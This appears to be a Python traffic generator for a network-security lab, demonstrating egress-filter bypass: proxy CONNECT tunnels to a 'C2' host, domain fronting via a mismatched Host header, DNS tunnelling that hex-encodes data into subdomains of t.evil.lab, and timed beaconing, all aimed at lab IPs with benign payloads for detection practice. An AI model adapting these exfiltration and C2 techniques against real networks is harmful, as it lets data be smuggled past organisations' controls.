#!/usr/bin/env python3
"""
Benign traffic generator for the Module 08 egress lab, run from inside the `client` container:

    docker compose exec client python /opt/client/beacon.py <mode> [options]

Modes (each demonstrates one filter-bypass idea from content.md; all traffic is benign):

  direct   try to reach the attacker directly at L3 (should FAIL - no route == perimeter firewall)
  web      GET a host THROUGH the proxy (allowlisted -> 200, non-allowlisted -> 403/TCP_DENIED)
  https    open a CONNECT tunnel through the proxy and speak TLS to the far end (HTTPS C2)
  front    domain fronting: route to an allowlisted host but set a different inner Host header
  dns      DNS tunnelling: hex-encode a benign string into a subdomain of t.evil.lab
  beacon   repeat `web`/`https` on a fixed interval, to produce a beaconing pattern to detect

Everything targets the lab's own containers by IP. Standard library only.
"""
import argparse
import binascii
import socket
import ssl
import struct
import sys
import time

PROXY = ("172.28.0.2", 3128)
RESOLVER = ("172.28.0.3", 53)
ATTACKER_IP = "172.29.0.20"   # on the "internet" net; client has NO route to it


def http_via_proxy(url_host, path="/task", host_header=None, scheme="http"):
    """Send a plaintext HTTP request through the proxy. Returns the status line."""
    host_header = host_header or url_host
    req = (
        f"GET {scheme}://{url_host}{path} HTTP/1.1\r\n"
        f"Host: {host_header}\r\n"
        f"User-Agent: lab-beacon/1.0\r\n"
        f"Connection: close\r\n\r\n"
    ).encode()
    with socket.create_connection(PROXY, timeout=5) as s:
        s.sendall(req)
        resp = s.recv(4096)
    status = resp.split(b"\r\n", 1)[0].decode("latin1", "replace")
    return status, resp


def connect_tls(connect_host, port=443, inner_host=None):
    """CONNECT tunnel through the proxy, then a TLS handshake + GET to the far end (HTTPS C2)."""
    inner_host = inner_host or connect_host
    with socket.create_connection(PROXY, timeout=5) as s:
        s.sendall(f"CONNECT {connect_host}:{port} HTTP/1.1\r\nHost: {connect_host}\r\n\r\n".encode())
        head = s.recv(4096)
        line = head.split(b"\r\n", 1)[0].decode("latin1", "replace")
        if b"200" not in head.split(b"\r\n", 1)[0]:
            return f"proxy refused CONNECT: {line}", None
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE   # lab self-signed cert
        tls = ctx.wrap_socket(s, server_hostname=inner_host)
        cipher = tls.cipher()
        tls.sendall(
            f"GET /task HTTP/1.1\r\nHost: {inner_host}\r\nConnection: close\r\n\r\n".encode()
        )
        body = tls.recv(4096)
        tls.close()
    return f"CONNECT ok ({line}); TLS={cipher[1]}/{cipher[0]}", body


def dns_query(name, qtype=1):
    """Build and send a raw DNS query to the resolver (the sanctioned DNS path)."""
    header = struct.pack(">HHHHHH", 0x1234, 0x0100, 1, 0, 0, 0)
    q = b"".join(bytes([len(lbl)]) + lbl.encode() for lbl in name.split(".")) + b"\x00"
    q += struct.pack(">HH", qtype, 1)
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(5)
    s.sendto(header + q, RESOLVER)
    try:
        resp, _ = s.recvfrom(4096)
    except socket.timeout:
        return "no response"
    finally:
        s.close()
    rcode = resp[3] & 0x0F
    return f"answered ({len(resp)} bytes, rcode={rcode})"


def exfil_name(payload, zone="t.evil.lab"):
    """Hex-encode a benign payload into the leftmost label of the attacker's zone."""
    return binascii.hexlify(payload.encode()).decode() + "." + zone


def main():
    ap = argparse.ArgumentParser(description="benign egress traffic generator (lab only)")
    ap.add_argument("mode", choices=["direct", "web", "https", "front", "dns", "beacon"])
    ap.add_argument("--host", default="allowed-cdn.lab", help="URL/CONNECT host (web/https/front)")
    ap.add_argument("--inner", default="c2.evil.lab", help="inner Host header (front/https)")
    ap.add_argument("--data", default="HELLO-LAB", help="benign payload to exfil (dns)")
    ap.add_argument("--type", default="A", choices=["A", "TXT"], help="DNS record type (dns)")
    ap.add_argument("--count", type=int, default=10, help="iterations (beacon/dns)")
    ap.add_argument("--interval", type=float, default=2.0, help="seconds between beacons")
    args = ap.parse_args()

    if args.mode == "direct":
        print(f"[*] trying DIRECT TCP to attacker {ATTACKER_IP}:443 (should fail - no route)...")
        try:
            socket.create_connection((ATTACKER_IP, 443), timeout=4).close()
            print("[!] connected -- segmentation is NOT enforced; check your networks")
        except OSError as exc:
            print(f"[+] blocked as expected: {exc}")

    elif args.mode == "web":
        status, _ = http_via_proxy(args.host)
        print(f"[*] GET http://{args.host}/task via proxy -> {status}")

    elif args.mode == "https":
        status, body = connect_tls(args.host, inner_host=args.inner)
        print(f"[*] HTTPS C2 via CONNECT {args.host}:443 -> {status}")
        if body:
            tail = body.split(b"\r\n\r\n", 1)[-1]
            print(f"    body: {tail[:40]!r}")

    elif args.mode == "front":
        status, _ = http_via_proxy(args.host, host_header=args.inner)
        print(f"[*] FRONT: route={args.host}  inner Host={args.inner} -> {status}")
        print("    (proxy allowed the front; attacker acted on the inner Host - check attacker log)")

    elif args.mode == "dns":
        for i in range(args.count):
            name = exfil_name(f"{args.data}-{i:03d}")
            res = dns_query(name, qtype=16 if args.type == "TXT" else 1)
            print(f"[*] DNS {args.type} {name[:48]}... -> {res}")

    elif args.mode == "beacon":
        print(f"[*] beaconing {args.count}x every {args.interval}s via CONNECT {args.host}:443")
        for i in range(args.count):
            status, _ = connect_tls(args.host, inner_host=args.inner)
            print(f"    beacon {i+1}/{args.count}: {status}")
            if i < args.count - 1:
                time.sleep(args.interval)


if __name__ == "__main__":
    sys.exit(main())
